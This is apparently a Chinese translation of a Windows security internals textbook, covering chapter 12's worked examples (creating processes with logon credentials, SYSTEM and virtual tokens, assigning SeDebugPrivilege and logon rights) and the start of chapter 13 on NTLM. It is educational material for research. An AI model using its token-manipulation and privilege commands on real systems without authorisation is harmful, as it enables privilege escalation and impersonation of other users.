你可以在调用`New-Win32Process`命令时指定`Credential`参数来使用`CreateProcessWithLogon`，如代码清单 12-8所示。




```
PS> $creds = Read-LsaCredential
UserName: alice
Domain: MINERAL
Password: ********

PS> $proc = New-Win32Process -CommandLine cmd.exe -Credential $creds
PS> $proc.Process.User
Name          Sid
----          ---
MINERAL\alice S-1-5-21-1195776225-522706947-2538775957-1110
```


*代码清单 12-8：使用New-Win32Process调用CreateProcessWithLogon*

这里我们读取*alice*用户的凭据，并使用`New-Win32Process`创建新进程，通过`Credential`参数指定凭据。这将调用`CreateProcessWithLogon` API。

该API会返回进程和线程句柄以供使用。例如，我们可以查询进程用户，结果显示它是使用*alice*用户的认证令牌创建的。

该API不允许你指定用户的登录类型（默认使用交互式登录），但你可以在`LogonFlags`参数中指定`NetCredentialsOnly`标志，以改用`NewCredentials`登录类型。

### 服务登录类型

在本章结束前，我们再详细讨论一下服务登录类型。服务控制管理器使用此登录类型为系统服务进程创建令牌。它允许任何已获得 `SeServiceLogonRight` 账户权限的用户账户进行身份验证。

Windows 提供了三种常见的预定义服务身份：LocalSystem、LocalService 和 NetworkService。它们由服务控制管理器（SCM）用于启动服务，不是通过普通用户名和密码维护的本地用户账户。三者的本地权限和网络身份不同，不能因为它们都用于运行服务就视为相同权限级别。

| 服务身份 | SID | 本地资源权限 | 访问网络资源时使用的身份 |
| --- | --- | --- | --- |
| LocalSystem（SYSTEM） | `S-1-5-18` | 权限很高，令牌包含 `NT AUTHORITY\SYSTEM` 和 `BUILTIN\Administrators` 等身份 | 使用计算机账户凭据 |
| LocalService | `S-1-5-19` | 接近普通本地用户，权限较少 | 默认以匿名身份访问网络资源 |
| NetworkService | `S-1-5-20` | 接近普通本地用户，权限较少 | 使用计算机账户凭据 |

*表 12-6：三种常见的预定义服务身份*

LocalSystem 在本机具有广泛的系统管理能力；LocalService 和 NetworkService 则通过较低的本地权限限制服务受损后的影响范围。后两者在常见默认配置中具有 `SeImpersonatePrivilege`，但这并不使它们等同于 Administrators：该特权允许服务在满足令牌模拟级别、来源和其他安全检查的条件下模拟客户端身份，不会自动把服务加入管理员组，也不会赋予其对所有本地对象的任意访问权。参见 [Microsoft：LocalSystem Account](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)、[LocalService Account](https://learn.microsoft.com/en-us/windows/win32/services/localservice-account) 和 [NetworkService Account](https://learn.microsoft.com/en-us/windows/win32/services/networkservice-account)。

IUSR（`S-1-5-17`）应单独看待。它是 IIS 匿名身份验证使用的内置身份，不属于上述三种 SCM 预定义服务账户，也不应被当成一个可用 `SECURITY_LOGON_TYPE.Service` 任意创建的服务账户。启用 IIS 匿名身份验证时，IIS 可以使用 IUSR 代表未提供凭据的访问者访问站点资源；资源 ACL 应按该匿名身份的实际权限进行配置。参见 [Microsoft：Understanding identities in IIS](https://learn.microsoft.com/en-us/troubleshoot/iis/understanding-identities)。

对于普通域或本地用户账户，服务登录通常要求账户具有 `SeServiceLogonRight`；这项用户权利与服务进程最终令牌中的特权不是同一概念。下面的代码清单使用 `Get-NtToken -WithTcb` 请求创建 SYSTEM 令牌。`SeTcbPrivilege` 表示调用者处于可信计算基（Trusted Computing Base，TCB）边界内，它不是普通管理员账户自动拥有的权限。这里的 `-WithTcb` 是该 NtObjectManager 示例所需的受信任调用路径，不应据此推断每一次 `LsaLogonUser` 调用或每一种服务登录都必须拥有 `SeTcbPrivilege`。

```
PS> Get-NtToken -Logon -LogonType Service -Domain 'NT AUTHORITY' -User SYSTEM 
-WithTcb
User                GroupCount PrivilegeCount AppContainer Restricted
----                ---------- -------------- ------------ ----------
NT AUTHORITY\SYSTEM 11         31             False        False

PS> Get-NtToken -Service System -WithTcb
User                GroupCount PrivilegeCount AppContainer Restricted
----                ---------- -------------- ------------ ----------
NT AUTHORITY\SYSTEM 11         31             False        False
```

*代码清单 12-9：获取* SYSTEM *用户令牌*

即使以管理员身份运行，您默认也不会获得 `SeTcbPrivilege`，因此该命令支持 `WithTcb` 参数，它会自动模拟一个启用了该特权的令牌。您还可以通过使用 `Service` 参数并指定要创建的服务用户名称来简化服务账户的创建。

### 工作示例

让我们通过一些示例来演示如何在本章介绍的各种命令在安全研究或系统分析中的应用。

#### 测试特权与登录账户权限

我在第10章中提到，可以使用`Add-NtAccountRight`命令将SID添加到账户权限列表中。现在我们已经知道如何对用户进行身份验证，接下来使用此命令来探索这些账户权限。在代码清单 12-10中，我们为新用户分配特权和登录账户权限。请以管理员身份运行这些命令。

```
PS> $password = Read-Host -AsSecureString -Prompt "Password"
Password: ********
❶ PS> $user = New-LocalUser -Name "Test" -Password $password
PS> $sid = $user.Sid.Value
❷ PS> $token = Get-NtToken -Logon -User $user.Name -SecurePassword $password
-LogonType Interactive
PS> $token.ElevationType
Default

PS> $token.Close()
❸ PS> Add-NtAccountRight -Privilege SeDebugPrivilege -Sid $sid
PS> $token = Get-NtToken -Logon -User $user.Name -SecurePassword $password
-LogonType Interactive
PS> Enable-NtTokenPrivilege -Token $token SeDebugPrivilege -PassThru
❹ WARNING: Couldn't set privilege SeDebugPrivilege

PS> $token.ElevationType
Limited

PS> $token.Close()
❺ PS> $token = Get-NtToken -Logon -User $user.Name -SecurePassword $password
-LogonType Network
PS> Enable-NtTokenPrivilege -Token $token SeDebugPrivilege -PassThru
Name             Luid              Enabled
----             ----              -------
❻ SeDebugPrivilege 00000000-00000014 True

PS> $token.ElevationType
Default

PS> $token.Close()
❼ PS> Add-NtAccountRight -LogonType SeDenyInteractiveLogonRight -Sid $sid
PS> Add-NtAccountRight -LogonType SeBatchLogonRight -Sid $sid
❽ PS> Get-NtToken -Logon -User $user.Name -SecurePassword $password
-LogonType Interactive
Get-NtToken : (0x80070569) - Logon failure: the user has not been granted
the requested logon type at this computer.

PS> $token = Get-NtToken -Logon -User $user.Name -SecurePassword $password
-LogonType Batch
PS> Get-NtTokenGroup $token | Where-Object {$_.Sid.Name -eq 
"NT AUTHORITY\BATCH"}
Sid        : S-1-5-3
Attributes : Mandatory, EnabledByDefault, Enabled
Enabled    : True
Mandatory  : True
DenyOnly   : False
❾ Name       : NT AUTHORITY\BATCH

PS> $token.Close()
❿ PS> Remove-NtAccountRight -Privilege SeDebugPrivilege -Sid $sid
PS> Remove-NtAccountRight -LogonType SeDenyInteractiveLogonRight -Sid $sid
PS> Remove-NtAccountRight -LogonType SeBatchLogonRight -Sid $sid
PS> Remove-LocalUser $user
```

*代码清单 12-10：为新用户分配账户权限*

我们首先创建一个新用户❶，并测试我们能否进行交互式身份验证❷。之所以能够这样做，是因为该用户自动成为*BUILTIN\Users*组的成员，该组默认拥有`SeInteractiveLogonRight`权限。我们还通过查看`ElevationType`参数来检查令牌是否因用户账户控制（UAC）而被过滤，该参数显示为`Default`，表明未发生过滤。

接下来，我们为用户分配`SeDebugPrivilege`特权❸。这是一个高级特权，因此我们应预期LSA会执行UAC过滤。当我们对该用户进行身份验证时，发现情况确实如此：我们无法启用`SeDebugPrivilege`，因为它已被过滤❹，且`ElevationType`现在设置为`Limited`。

然而，我们可以改用网络身份验证❺，这种方式不受默认UAC过滤规则的影响。现在我们可以启用`SeDebugPrivilege`❻，`ElevationType`再次变为`Default`，表明未发生过滤。

然后，我们测试登录账户权限。请记住，用户因是*BUILTIN\Users*组的成员而获得`SeInteractiveLogonRight`权限。我们不能在不将其从该组移除的情况下删除该登录权限，因此我们改为通过将其SID添加到`SeDenyInteractiveLogonRight`来明确拒绝该特定用户的此权限❼。然后，我们通过尝试交互式登录❽来验证预期行为，此时会返回错误。

我们还将用户的SID添加到`SeBatchLogonRight`，这允许他们以批处理登录会话进行身份验证。通常，只有*Administrators*组的成员才能获得此访问权限。我们通过检查LSA分配的*NT AUTHORITY\BATCH*组来验证我们已作为批处理登录会话进行身份验证❾。

最后，我们使用`Remove-NtAccountRight`命令清理账户权限分配❿。这并非严格必要，因为当本地用户被删除时，LSA会清理这些分配，但我在此包含这些操作是为了演示该命令的使用。

#### 在不同控制台会话中创建进程

在某些场景下，您可能希望在不同的控制台会话中启动进程。例如，如果您在会话0中作为系统服务运行代码，您可能希望在当前已认证用户的桌面上显示消息。

要在另一个桌面上成功创建进程，您需要`SeTcbPrivilege`来更改令牌的会话ID，以及`SeAssignPrimaryTokenPrivilege`来创建进程。默认情况下，管理员用户不具备这两个特权，因此要测试此处提供的示例代码，您需要以*SYSTEM*用户身份运行PowerShell。

首先，以管理员身份运行以下命令，在您的桌面上创建一个具有所需特权的shell进程：

```
PS> Start-Win32ChildProcess ((Get-NtProcess -Current).Win32ImagePath)
-RequiredPrivilege SeTcbPrivilege,SeAssignPrimaryTokenPrivilege
```

接下来，确保在同一台机器的不同桌面上同时有两个用户已认证。如果您使用快速用户切换，您将能够轻松确认每个桌面上都创建了一个进程。

代码清单 12-11首先查找新进程的控制台会话。请以*SYSTEM*用户身份运行这些命令。

```
PS> $username = "GRAPHITE\user"
❶ PS> $console = Get-NtConsoleSession |
Where-Object FullyQualifiedUserName -eq $username
❷ PS> $token = Get-NtToken -Duplicate -TokenType Primary
PS> Enable-NtTokenPrivilege SeTcbPrivilege
PS> $token.SessionId = $console.SessionId
PS> $cmd = "cmd.exe"
❸ PS> $proc = New-Win32Process $cmd -Token $token -Desktop "WinSta0\Default"
-CreationFlags NewConsole
❹ PS> $proc.Process.SessionId -eq $console.SessionId
True

PS> $proc.Dispose()
PS> $token.Close()
```

*代码清单 12-11：在不同控制台会话中创建新进程*

我们首先选择属于名为*GRAPHITE\user*的用户的控制台会话❶。然后，我们创建当前令牌（属于*SYSTEM*用户）的副本，启用`SeTcbPrivilege`，并将控制台会话ID分配给该令牌❷。

使用这个新令牌，我们可以通过`New-Win32Process`命令创建新进程，并指定`Token`参数❸。在此例中，我们创建的是记事本的副本，但您可以通过更改命令将此进程改为任何您想要的应用程序。另请注意，我们为新进程设置了窗口站和桌面的名称，用反斜杠分隔。分别使用`WinSta0`和`Default`可确保我们在默认桌面上创建应用程序；否则，用户界面将被隐藏。

我们可以通过比较预期会话ID与实际分配给进程的会话ID来验证我们已在目标会话中创建了进程❹。在此例中，比较返回True，表示成功。如果你现在切换回另一个用户，应该会在桌面上看到以*SYSTEM*用户身份运行的记事本副本。

#### 使用 Virtual 登录提供程序创建虚拟主体令牌

第 10 章介绍过 `Add-NtSidName`，它可以在 LSA 中注册自定义 SID 与名称之间的映射。这里的“虚拟”指 NtObjectManager 提供的 `Virtual` 登录提供程序：它利用已注册的 SID 映射构造一个访问令牌，而不是在 SAM 或 Active Directory 中创建一个真实用户账户。它也不是 Windows 服务的虚拟账户（例如 `NT SERVICE\\服务名`），更不是 gMSA 或 AppContainer 身份。

代码清单 12-12 演示如何注册一组自定义 SID，并使用 `Virtual` 登录提供程序创建对应令牌。此操作属于受信任的令牌构造能力，需要 `SeTcbPrivilege`；它适合用于本地安全研究和访问检查测试，不能作为真实用户身份验证或远程网络凭据的替代品。请以受控的 SYSTEM 上下文运行这些命令。




```
PS> $domain_sid = Get-NtSid "S-1-5-99" ❶
PS> $group_sid = Get-NtSid -BaseSid $domain_sid -RelativeIdentifier 0
PS> $user_sid = Get-NtSid -BaseSid $domain_sid -RelativeIdentifier 1
PS> $domain = "CUSTOMDOMAIN"
PS> $group = "ALL USERS"
PS> $user = "USER"
PS> $token = Invoke-NtToken -System {❷
    Add-NtSidName -Domain $domain -Sid $domain_sid -Register ❸
    Add-NtSidName -Domain $domain -Name $group -Sid $group_sid -Register
    Add-NtSidName -Domain $domain -Name $user -Sid $user_sid -Register
    Add-NtAccountRight -Sid $user_sid -LogonType SeInteractiveLogonRight ❹
    Get-NtToken -Logon -Domain $domain -User $user -LogonProvider Virtual
-LogonType Interactive ❺
    Remove-NtAccountRight -Sid $user_sid -LogonType SeInteractiveLogonRight ❻
    Remove-NtSidName -Sid $domain_sid -Unregister
}
PS> Format-NtToken $token -User -Group
USER INFORMATION
----------------
Name              Sid
----              ---
CUSTOMDOMAIN\User S-1-5-99-1 ❼

GROUP SID INFORMATION
-----------------
Name                                   Attributes
----                                   ----------
Mandatory Label\Medium Mandatory Level Integrity, IntegrityEnabled
Everyone                               Mandatory, EnabledByDefault, Enabled
BUILTIN\Users                          Mandatory, EnabledByDefault, Enabled
NT AUTHORITY\INTERACTIVE               Mandatory, EnabledByDefault, Enabled
NT AUTHORITY\Authenticated Users       Mandatory, EnabledByDefault, Enabled
NT AUTHORITY\This Organization         Mandatory, EnabledByDefault, Enabled
NT AUTHORITY\LogonSessionId_0_10173    Mandatory, EnabledByDefault, Enabled, LogonId
CUSTOMDOMAIN\ALL USERS                 Mandatory, EnabledByDefault, Enabled ❽
```


*代码清单 12-12：使用 Virtual 登录提供程序创建虚拟主体令牌*

我们首先设置后续命令需要的参数❶，并创建三个自定义 SID：域 SID、组 SID 和用户 SID。这些值只用于本例，不需要对应真实的域或账户。随后，我们模拟 *SYSTEM* 令牌❷，因为注册自定义 SID 映射及使用此虚拟登录路径需要 `SeTcbPrivilege`。

接着使用 `Add-NtSidName` 注册三个 SID❸。必须指定 `Register` 参数；否则，SID 映射只会进入 PowerShell 模块的名称缓存，不会注册到 LSASS。随后，为自定义用户 SID 分配 `SeInteractiveLogonRight`❹，使本例请求的 Interactive 登录类型通过相应账户权限检查。这里设置的是 LSA 的账户权限，不是创建 SAM 用户或域用户。

然后调用 `Get-NtToken`，指定 `Virtual` 登录提供程序和 `Interactive` 登录类型❺。由于这是虚拟令牌构造流程，不需要真实账户密码；但它依赖受信任的调用上下文和 `SeTcbPrivilege`。这一步不会向 SAM 或域控制器验证该自定义主体的密码，也不会为它创建可用于网络身份验证的凭据。

清理时，先移除刚才添加的账户权限，再注销域 SID 映射❻。注销域 SID 会连带移除本例注册的组和用户名称映射。

最后检查返回令牌❼❽。令牌包含自定义用户 SID 和相应组 SID；如果没有为组 SID 注册名称映射，SID 仍可存在于令牌中，只是无法解析为友好名称。该令牌可用于本机的令牌分析、模拟和访问检查测试，但它不代表一个真实账户，也不会因此获得该账户的网络凭据或远程登录能力。

### 总结

如你所见，交互式身份验证——即用于访问Windows桌面的过程——是一个极其复杂的主题。该身份验证过程需要结合用户界面（用于收集凭据）和Winlogon进程（用于调用LSA的`LsaLogonUser` API）。一旦API验证了用户的凭据，它就会创建一个新的登录会话，并生成一个令牌，Winlogon可以使用该令牌来创建用户的初始进程。登录会话还可以缓存凭据，这样用户就不必为了访问网络服务而重新输入它们。

接下来，我们定义了本地身份验证和域身份验证之间的区别。这里我们仅简要介绍了Netlogon如何工作，但将在第14章中更详细地介绍更常见的Kerberos。在掌握了基本身份验证机制的基础上，我们讨论了LSA如何使用用户信息来构建令牌，包括如何分配组和特权，以及UAC如何导致管理员令牌过滤。

然后，我们讨论了如何使用 PowerShell 模块的 `Get-NtToken` 命令调用 `LsaLogonUser`。通过显式凭据创建的令牌，其起源登录会话可能与调用者的 `AuthenticationId` 匹配；在满足模拟级别、完整性和其他 SRM 检查时，这构成无需 `SeImpersonatePrivilege` 的一种特定允许路径。我们还比较了 `CreateProcessAsUser`、`CreateProcessWithTokenW` 和 `CreateProcessWithLogonW` 的权限边界，以及它们对令牌和 Windows Session 的不同要求。

最后，我们区分了服务登录类型、LocalSystem/LocalService/NetworkService 三种预定义服务身份，以及 IIS 的 IUSR 匿名身份，并说明 `SeTcbPrivilege` 与 `SeImpersonatePrivilege` 并不等同于普通管理员组成员资格。在下一章中，我们将开始探索网络身份验证如何允许用户访问另一台 Windows 系统上的资源。这也将帮助我们理解域身份验证所使用的协议。

## 13. 网络身份验证

上一章介绍了交互式身份验证，即用户登录 Windows 计算机并与桌面进行交互的过程。本章将讨论另一种场景：用户已经在一台 Windows 计算机上完成身份验证，随后希望访问另一台 Windows 计算机上的资源。这类通过网络进行的身份验证称为*网络身份验证*。

最直接的做法似乎是将用户凭据发送到远程系统，再由远程服务调用 `LsaLogonUser` API，并指定网络登录类型，从而创建一个非交互式登录会话。但这种方式并不安全。为了调用 `LsaLogonUser`，面向网络的服务必须掌握用户的完整凭据；这会带来两个问题：首先，我们必须信任远程服务能够安全地处理这些凭据；其次，如果身份验证发生在不安全的网络上，攻击者就可能截获凭据。

为降低这些风险，Windows 实现了多种网络身份验证协议。这些协议不需要将用户的完整凭据交给网络服务，也不需要在网络上传输明文密码。当然，具体协议仍可能存在例外情况，本章会逐一说明。

这些网络身份验证协议由上一章介绍的安全包实现，并通过通用 API 提供给应用程序。这样，应用程序就可以在不大幅修改自身代码的情况下，切换所使用的身份验证协议。

本章首先介绍 *NT LAN Manager（NTLM）* 身份验证协议。NTLM 是 Windows 仍在使用的历史最悠久的网络身份验证协议之一。我们将分析它如何使用用户凭据完成身份验证，同时避免在网络上传输用户密码。随后，本章将介绍一种常见攻击——*NTLM 中继*，以及 Microsoft 为缓解这类攻击采取的措施。

### NTLM 网络身份验证

NTLM 源自 *LAN Manager（LM）* 身份验证协议。LM 最初作为 LAN Manager 操作系统的一部分，为服务器消息块（Server Message Block，SMB）文件共享协议提供身份验证支持。Microsoft 在 Windows 3.11（即 Windows for Workgroups）中重新实现了该协议，并在推出 Windows NT 时进一步扩展，将其称为 NTLM。

在较新的 Windows 版本中，可以遇到三种 NTLM 变体：

**NTLMv1**：最初的 NTLM 版本，随 Windows NT 3.1 引入。

**NTLMv2**：在 NT 4 Service Pack 4 中引入的 NTLM 版本，增加了额外的安全特性。

**NTLM2 Session（NTLMv1 Extended Session Security）**：在 NTLMv1 基础上使用扩展会话安全机制，不应与使用 NTLMv2 响应算法的 NTLMv2 身份验证混淆。

本章重点介绍 NTLMv2。不同 Windows 版本和安全策略会决定允许的身份验证模式；现代环境应优先使用 Kerberos，并限制不再需要的 NTLM 使用。需要特别区分 NTLM 版本选择与能力协商：NTLM 消息中的 NegotiateFlags 用于协商协议能力，但不会通过这些标志自动协商出双方共同选择的 NTLMv1 或 NTLMv2 版本。

图 13-1 概述了 Windows 客户端应用程序与 Windows 服务器之间的 NTLM 身份验证过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure13-1.webp)

图 13-1：NTLM 身份验证协议概览

以面向连接的 NTLM 为例，客户端和服务器通过应用协议交换由安全包处理的二进制身份验证令牌。三个主要消息类型如下。它们是协议消息，不等同于 Windows 内核中的访问令牌对象。

- **NEGOTIATE（Type 1）**：客户端发送支持或请求的协议能力标志❶。
- **CHALLENGE（Type 2）**：服务器返回相关能力标志和服务器质询值，并可包含目标信息等数据❷。
- **AUTHENTICATE（Type 3）**：客户端基于账户凭据及质询等协议输入形成响应，并提交相关身份信息及适用的其他字段。服务器或权威认证机构根据协议规则验证该响应❸；密码本身并不作为该消息的明文凭据传输。

NTLM 的网络消息由应用程序或其协议实现负责传输，安全包负责生成和处理相应的认证数据。对域账户的验证还可能涉及域控制器。Microsoft 的 [MS-NLMP 协议规范](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/907f519d-6217-45b1-b421-dca10fc8af0d) 定义了上述消息及相关处理规则。本章后续将结合示例讨论具体字段和行为。

#### 补充原理：NTLM 与 Kerberos 的认证信任模型

NTLM 和 Kerberos 都可以避免向目标服务直接提交用户明文密码，但二者建立信任的方式不同。不能因为某个 Windows 应用支持这两种协议，就认为它们在网络中交换的凭据或依赖的验证者相同。

| 比较维度 | NTLM（域账户场景） | Kerberos（普通域服务场景） |
| --- | --- | --- |
| 基本模型 | 质询—响应 | 由可信 KDC 分发票据与会话密钥 |
| 用户如何证明身份 | 根据账户凭据及本次质询构造响应 | 初始认证取得凭据，后续通过认证器证明持有会话密钥 |
| 域控制器的作用 | 成员服务器通常经 Netlogon 请求域控制器验证响应 | KDC 签发 TGT 与服务票据 |
| 目标服务的验证 | 处理认证交换并使用权威验证结果建立上下文 | 使用对应服务密钥与会话密钥验证票据和认证器，按适用规则处理授权数据 |
| 访问其他服务 | 第一跳认证不会自然产生可供第二跳使用的用户凭据 | 可使用已有 TGT 获取其他服务票据；服务代表用户访问后端仍受委派策略限制 |
| 目标服务身份与消息保护 | 取决于协议能力、目标信息、通道绑定及应用配置 | 支持面向服务主体的票据及按需相互认证，数据保护仍需应用协议协商 |

这里的差异是正常协议的架构差异，而不是简单的“NTLM 有三条消息、Kerberos 有六条消息”。Kerberos 可复用缓存凭据，NTLM 也可能在应用中复用已建立的安全上下文。两种机制都不直接决定业务访问权限；认证后的资源授权仍由应用及操作系统负责。

Windows 应用常通过 SSPI 的 Negotiate 安全包选择可用机制。最终使用哪一种，应以实际建立的安全上下文或相应审核事件为准，而非依据界面上显示的“Windows Authentication”名称推断。第 15 章将进一步介绍 Negotiate 与 SPNEGO。

参考：[MS-NLMP](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/907f519d-6217-45b1-b421-dca10fc8af0d)、[Microsoft Negotiate](https://learn.microsoft.com/en-us/windows/win32/secauthn/microsoft-negotiate)、[RFC 4120](https://www.rfc-editor.org/rfc/rfc4120.html)。

#### 使用 PowerShell 进行 NTLM 认证

让我们使用 PowerShell 执行网络认证，以便您查看认证令牌包含的信息。我们将使用本地用户账户，尽管域账户同样适用。

##### 初始化客户端

认证过程始于客户端应用程序调用安全支持提供程序接口（SSPI）API `AcquireCredentialsHandle`。系统实现了 SSPI API，以抽象化由安全包实现的认证协议。这使得应用程序能够更轻松地更改其使用的网络认证协议。

此 `AcquireCredentialsHandle` API 选择用于网络认证的安全包，并在需要时为认证提供显式凭据。它返回一个句柄，供第二个 SSPI API `InitializeSecurityContext` 使用，该 API 使用所选的安全包，但在 LSA 中执行。

LSA 中的安全包处理 `InitializeSecurityContext`，然后请求并返回一个 NEGOTIATE 认证令牌给调用者。NEGOTIATE 令牌描述了客户端支持哪些认证功能，并应通过网络协议发送给服务器。代码清单 13-1 在 PowerShell 中执行此客户端初始化。




```
PS> $credout = New-LsaCredentialHandle -Package "NTLM"
-UseFlag Outbound -UserName $env:USERNAME -Domain $env:USERDOMAIN
PS> $client = New-LsaClientContext -CredHandle $credout
PS> $negToken = $client.Token
PS> Format-LsaAuthToken -Token $negToken
<NTLM NEGOTIATE>
Flags: Unicode, Oem, RequestTarget, NTLM, AlwaysSign, ExtendedSessionSecurity,
Version, Key128Bit, Key56Bit
Version: 10.0.XXXXX.XX
```


*代码清单 13-1：初始化客户端进行 NTLM 认证并格式化 NEGOTIATE 认证令牌*

我们首先使用 `New-LsaCredentialHandle` 命令获取凭据句柄，该命令调用 `AcquireCredentialsHandle`。通过使用 `Package` 参数指定 NTLM，我们选择使用 NTLM 安全包。我们还指定这些凭据用于出站认证（即从客户端到服务器）。最后，我们指定当前环境中的用户名和域。

请注意，我们没有向 `AcquireCredentialsHandle` 提供显式密码。这是因为本例请求的是当前登录会话的默认凭据，SSPI/安全包可以在 LSA 管理的安全上下文中取得完成 NTLM 认证所需的凭据材料。应用程序无需读取或传递用户的明文密码，也不应把这一机制描述为“LSA 在登录会话中缓存了明文密码”。这正是集成 Windows 身份验证（Integrated Windows Authentication，IWA）的重要特征：应用程序可以使用当前登录身份自动建立网络安全上下文，而不必再次提示用户输入密码。

使用凭据句柄，我们通过调用 `New-LsaClientContext` 命令并指定该句柄来创建客户端认证上下文。在底层，此命令会调用 `InitializeSecurityContext` API。如果 API 调用成功，客户端上下文现在将包含 NEGOTIATE 令牌。我们保存一份令牌副本以备后用，然后将其传递给 `Format-LsaAuthToken` 命令以解析其内容并打印到 shell 中。

令牌的主要组成部分是一系列标志，这些标志反映了客户端请求的功能、客户端支持的功能以及令牌的哪些部分是有效的。在此例中，令牌设置了九个标志，尽管这些标志可能因系统配置而异。表 13-1 展示了这些标志在此上下文中的含义。

| 标志名称 | 描述 |
| --- | --- |
| Unicode | 请求使用 Unicode 字符编码。 |
| Oem | 请求使用 OEM 字符编码。 |
| RequestTarget | 请求服务器在 CHALLENGE_MESSAGE 中提供目标名称（TargetName）。 |
| NTLM | 表示使用 NTLM 协议进行身份验证；它不是“请求发送 NTLM Hash”，也不单独决定使用 NTLMv1 还是 NTLMv2 响应算法。 |
| AlwaysSign | 要求建立会话密钥，以支持认证消息完整性相关处理；它不表示对密码或整个认证消息进行加密。 |
| ExtendedSessionSecurity | 请求扩展会话安全（ESS）。它常被称为 NTLM2 Session Security，是 NTLMv1 结合扩展会话安全的模式，不等同于 NTLMv2 响应算法。 |
| Version | 请求包含可选的 Version 结构，提供客户端操作系统版本和 NTLM 修订号等信息；主要用于调试，不用于协商 NTLMv1/NTLMv2。 |
| Key128Bit | 请求协商 128 位会话密钥；其使用还取决于是否协商签名或密封等功能。 |
| Key56Bit | 请求协商 56 位会话密钥；其使用同样受签名/密封协商和双方策略约束。 |

需要特别注意 `ExtendedSessionSecurity` 的含义。它表示双方支持扩展会话安全（ESS），而不是选择 NTLMv2 响应算法。所谓 NTLM2 Session Security，指的是 NTLMv1 使用扩展会话安全的模式；它与 NTLMv2 身份验证中的响应计算不是同一概念。NTLMv1 或 NTLMv2 的选择由客户端和服务器预先配置的版本策略决定，不是通过 `NegotiateFlags` 自动协商出来的。`Version` 标志只控制是否携带可选的 Version 结构；该结构主要用于调试，不能用来判断本次认证最终采用了哪一种 NTLM 响应算法。参见 [MS-NLMP：Versioning and Capability Negotiation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/10691036-e7f7-46d6-8aad-cab283993bd8) 和 [NEGOTIATE flags](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/99d90ff4-957f-4c8a-80e4-5bfe5a9a9832)。

为保护认证交换的完整性，NTLM 可以在 AUTHENTICATE_MESSAGE 中携带消息完整性代码（Message Integrity Code，MIC）。MIC 不是加密后的哈希，也不是对密码进行加密；它是使用会话密钥材料计算的 HMAC-MD5，用于校验 NEGOTIATE_MESSAGE、CHALLENGE_MESSAGE 和 AUTHENTICATE_MESSAGE 是否在交换过程中被篡改。验证 MIC 失败时，服务器必须拒绝本次身份验证。MIC 保护的是认证消息完整性，不等同于后续应用数据的签名或密封。参见 [MS-NLMP：Server Response Checking](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/34a9417d-7cc0-43b0-b61c-1f19740df66f)。

`Key56Bit` 和 `Key128Bit` 表示会话密钥长度协商能力，不是“签名密钥”的长度标记。最终是否使用这些长度，要看客户端与服务器在 CHALLENGE_MESSAGE 中协商出的标志，以及双方的安全策略。协议保留较弱密钥长度用于兼容旧系统，但现代 Windows 默认配置通常只支持 128 位会话密钥；不能只看客户端发出的 NEGOTIATE_MESSAGE 就断定最终采用的密钥长度。`Format-LsaAuthToken` 命令隐藏了认证令牌的底层二进制值，但为了以十六进制查看令牌，我们可以向此命令传递 `AsBytes` 参数，如代码清单 13-2 所示。




```
PS> Format-LsaAuthToken -Token $client.Token -AsBytes
          00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
❶ 00000000: 4E 54 4C 4D 53 53 50 00 01 00 00 00 07 82 08 A2  - NTLMSSP.........
00000010: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00  - ................
00000020: 0A 00 BA 47 00 00 00 0F                          - ...G....
```


*代码清单 13-2：以十六进制格式化认证令牌*

在十六进制中，我们可以看到数据开头有一个格式指示符 `NTLMSSP` ❶。如果您在分析的数据中看到此指示符，很可能遇到了 NTLM 网络认证过程。我不会显示其余令牌的十六进制，因为如果您有兴趣查看十六进制输出，修改脚本以显示它是很容易的。

##### 初始化服务器

客户端已初始化其认证上下文并生成了 NEGOTIATE 令牌。现在，它必须将此令牌发送到服务器应用程序，以便服务器初始化自己的认证上下文。当服务器收到令牌时，它使用 `AcceptSecurityContext` API 将其传递给 LSA。LSA 检查令牌，确定其是否支持请求的功能，并生成 CHALLENGE 认证令牌作为响应。此令牌允许服务器验证客户端没有重放先前认证交换中捕获的值。

让我们使用 PowerShell 演示服务器对 NTLM 的处理。在 代码清单 13-3 中，我们在与客户端相同的进程中创建服务器认证上下文（但请记住，服务器通常运行在不同的系统上）。




```
PS> $credin = New-LsaCredentialHandle -Package "NTLM" -UseFlag Inbound
PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext -Server $server -Token $client.Token
PS> $challengeToken = $server.Token
PS> Format-LsaAuthToken -Token $server.Token
<NTLM CHALLENGE>
Flags     : Unicode, RequestTarget, NTLM, AlwaysSign, TargetTypeDomain,
ExtendedSessionSecurity, TargetInfo, Version, Key128Bit, Key56Bit
TargetName: DOMAIN
Challenge : D568EB90F6A283B8
Reserved  : 0000000000000000
Version   : 10.0.XXXXX.XX
=> Target Info
NbDomainName - DOMAIN
NbComputerName - GRAPHITE
DnsDomainName - domain.local
DnsComputerName - GRAPHITE.domain.local
DnsTreeName - domain.local
Timestamp - 5/1 4:21:17 PM
```


*代码清单 13-3：初始化服务器进行 NTLM 认证并格式化 CHALLENGE 认证令牌*

我们首先创建入站凭据句柄。执行此操作时无需提供任何凭据；实际上，即使提供了凭据，NTLM 也会忽略它们。接下来，我们创建服务器的身份验证上下文，并通过调用 `Update-LsaServerContext` PowerShell 命令将客户端的 NEGOTIATE 令牌提供给 `AcceptSecurityContext` API。如果 LSA 接受了 NEGOTIATE 令牌，服务器上下文将包含其自身的令牌，即 CHALLENGE 令牌。与之前一样，我们捕获该令牌以供后续使用，并将其传递给 `Format-LsaAuthToken` 以打印其中包含的信息。

令牌的标志表示网络身份验证过程支持的值，这些值基于客户端发送的标志。例如，在 代码清单 13-1 中，我们看到客户端在其 NEGOTIATE 令牌中同时设置了 `Oem` 和 `Unicode` 字符串格式标志，表明它可以支持 Unicode 和字节字符格式的字符串。服务器已选择以 Unicode 格式发送字符串，因此它在 CHALLENGE 令牌中清除了 `Oem` 标志。

